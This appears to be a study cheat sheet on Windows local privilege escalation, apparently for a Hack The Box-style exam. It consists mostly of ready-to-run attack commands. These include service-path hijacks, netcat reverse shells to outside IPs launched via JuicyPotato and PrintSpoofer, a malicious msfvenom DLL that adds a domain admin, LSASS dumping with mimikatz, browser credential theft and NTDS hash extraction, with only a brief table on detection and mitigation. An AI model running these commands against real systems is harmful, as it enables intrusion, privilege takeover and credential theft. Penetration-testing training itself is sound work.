
---

## 📋 Overview

This cheat sheet covers the essential commands for identifying and exploiting local privilege escalation vectors on Windows, ranging from misconfigured services and weak file permissions to token impersonation and credential harvesting.

**Key Concepts:**
- Situational Awareness & OS Enumeration
- Service & Registry Misconfigurations
- Token Impersonation (Potato Attacks)
- DLL Hijacking & Driver Loading
- Credential Theft & Event Log Mining

---

## 🔍 Phase 1: Discovery & Enumeration

### Network & Situational Awareness
```cmd
ipconfig /all
arp -a
route print
query user
netstat -ano
```

### Protections & Environment
```powershell
Get-MpComputerStatus
Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections
Get-AppLockerPolicy -Local | Test-AppLockerPolicy -path C:\Windows\System32\cmd.exe -User Everyone
set
cmd /c echo %PATH%
```

### System Information & Patch Level
```cmd
systeminfo
wmic qfe
wmic product get name
tasklist /svc
```

### User, Group & Privilege Context
```cmd
echo %USERNAME%
whoami /priv
whoami /groups
net user
net localgroup
net localgroup administrators
net accounts
```

### Named Pipes
```cmd
pipelist.exe /accepteula
```
```powershell
gci \\.\pipe\
accesschk.exe /accepteula \\.\Pipe\lsass -v
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Command to Identify | Impact |
|---|---|---|
| **Unquoted Service Paths** | `wmic service get name,pathname \| findstr /i "auto" \| findstr /i /v "c:\windows\\" \| findstr /i /v """` | Arbitrary Code Execution |
| **Weak Service Registry ACLs** | `accesschk.exe /accepteula "user" -kvuqsw hklm\System\CurrentControlSet\services` | Service Binary/ImagePath Hijack |
| **Always Install Elevated** | `reg query HKCU\Software\Policies\Microsoft\Windows\Installer` & `HKLM\...` | SYSTEM shell via MSI |
| **UAC Enabled/Level** | `REG QUERY HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA` | Determines UAC bypass needs |
| **Cleartext Passwords** | `findstr /SIM /C:"password" *.txt *.ini *.cfg *.xml` | Immediate credential compromise |

### Credential Hunting Checklist
- [ ] Search file contents: `findstr /si password *.xml *.ini *.txt *.config`
- [ ] Search file extensions: `dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*`
- [ ] Check PowerShell History: `gc (Get-PSReadLineOption).HistorySavePath`
- [ ] Check Saved Creds/WiFi: `cmdkey /list`, `netsh wlan show profile <name> key=clear`
- [ ] Search Chrome Dictionary: `gc 'C:\Users\*\AppData\Local\Google\Chrome\User Data\Default\Custom Dictionary.txt' | Select-String password`

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Service Misconfigurations
```cmd
:: Modify service binary path
sc config AppReadiness binPath= "cmd /c net localgroup Administrators server_adm /add"

:: Replace weak permission service binary
icacls "C:\Program Files (x86)\PCProtect\SecurityService.exe"
cmd /c copy /Y SecurityService.exe "C:\Program Files (x86)\PCProtect\SecurityService.exe"

:: Change ImagePath via PowerShell
Set-ItemProperty -Path HKLM:\SYSTEM\CurrentControlSet\Services\ModelManagerService -Name "ImagePath" -Value "C:\Users\john\Downloads\nc.exe -e cmd.exe 10.10.10.205 443"
```

### Attack Vector 2: Token Impersonation (SeImpersonatePrivilege)
```cmd
:: JuicyPotato
c:\tools\JuicyPotato.exe -l 53375 -p c:\windows\system32\cmd.exe -a "/c c:\tools\nc.exe 10.10.14.3 443 -e cmd.exe" -t *

:: PrintSpoofer
c:\tools\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.14.3 8443 -e cmd"
```

### Attack Vector 3: DLL Hijacking & DNS Abuse
```bash
# Generate malicious DLL
msfvenom -p windows/x64/exec cmd='net group "domain admins" netadm /add /domain' -f dll -o adduser.dll
```
```cmd
:: Load custom DLL into DNS service
dnscmd.exe /config /serverlevelplugindll adduser.dll

:: UAC Bypass via srrstr.dll
rundll32 shell32.dll,Control_RunDLL C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll
```

### Attack Vector 4: Always Install Elevated & MSSQL
```cmd
:: Always Install Elevated (MSI)
msiexec /i c:\users\htb-student\desktop\aie.msi /quiet /qn /norestart
```
```python
# MSSQL xp_cmdshell
mssqlclient.py sql_dev@10.129.43.30 -windows-auth
> enable_xp_cmdshell
> xp_cmdshell whoami
```

---

## 🧠 Phase 4: Post-Exploitation

### Credential Dumping & Harvesting
```cmd
:: LSASS Memory Dump
procdump.exe -accepteula -ma lsass.exe lsass.dmp

:: Mimikatz (Offline)
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords

:: Browsers & Tools
.\SharpChrome.exe logins /unprotect
.\lazagne.exe all
Invoke-SessionGopher -Target WINLPE-SRV01
```

### Active Directory / NTDS Pillaging
```cmd
:: Copy NTDS.dit using Robocopy
robocopy /B E:\Windows\NTDS\ ntds ntds.dit
```
```bash
# Extract hashes remotely
secretsdump.py -ntds ntds.dit -system SYSTEM -hashes lmhash:nthash LOCAL
```

### File Ownership & ACL Takeover
```cmd
dir /q C:\backups\wwwroot\web.config
takeown /f C:\backups\wwwroot\web.config
icacls "C:\backups\wwwroot\web.config" /grant htb-student:F
```

### Event Log Mining
```powershell
wevtutil qe Security /rd:true /f:text | Select-String "/user"
Get-WinEvent -LogName security | where {$_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'} | Select-Object @{name='CommandLine';expression={$_.Properties[8].Value}}
```

---

## 🗺️ Exam Mental Model

```text
Initial Shell -> Enumerate (whoami, systeminfo, netstat) -> 
Hunt Misconfigs (Services, UAC, AIE) -> Hunt Creds (Files, History, Browsers) -> 
Exploit (Potato, DLL, Service Binary) -> Dump LSASS/NTDS -> Pivot
```

> [!SUCCESS] Windows Privesc Rule of Thumb
> Always check `whoami /priv` immediately. If you see `SeImpersonatePrivilege` or `SeLoadDriverPrivilege`, you are one Potato attack or Driver load away from SYSTEM.

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection | Mitigation |
|---|---|---|
| **LSASS Dumping** | Sysmon Event ID 10 (Process Access), EDR alerts on `procdump`/`mimikatz` | Enable Credential Guard, Run LSASS as PPL (Protected Process Light) |
| **Unquoted Paths** | Sysmon Event ID 1 (Process Creation) showing unexpected child processes | Quote all service binary paths, restrict write access to `C:\Program Files` |
| **Token Impersonation** | Event ID 4624 (Logon Type 3/Network) with anomalous service accounts | Patch OS (mitigates older Potato exploits), restrict `SeImpersonatePrivilege` |
| **Always Install Elevated** | Event ID 1033/11707 (MsiInstaller), unexpected `msiexec` executions | Disable "Always install elevated" GPO policy |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **File Transfers:** Use `certutil.exe -urlcache -split -f http://<IP>/file file` when native tools are restricted.
> 2. **Scheduled Tasks:** Don't forget to check `schtasks /query /fo LIST /v` and `Get-ScheduledTask` for tasks running as SYSTEM with weak folder permissions.
> 3. **Driver Loading:** If you have `SeLoadDriverPrivilege`, use `EoPLoadDriver.exe` to load a vulnerable driver (like Capcom.sys) and execute kernel-level shellcode.
> 4. **VMDK/VHDX:** If you find virtual disk backups, mount them on Linux using `guestmount -a disk.vmdk -i --ro /mnt/vmd` to extract SAM/SYSTEM hives offline.

---

## 🔗 Related Topics

- [[Active Directory Methodology]]
- [[AV/EDR Evasion Techniques]]
- [[Living off the Land (LotL) Binaries]]
- [[Kerberos & NTLM Relay Attacks]]

---

## 🧪 Practice

- [ ] HTB Room: Windows Local Privilege Escalation
- [ ] CTF Challenge: Hack The Box (e.g., Blue, Legacy, Granny)
- [ ] Manually exploit an unquoted service path without using PowerUp
- [ ] Extract hashes from an LSASS dump using Mimikatz offline
```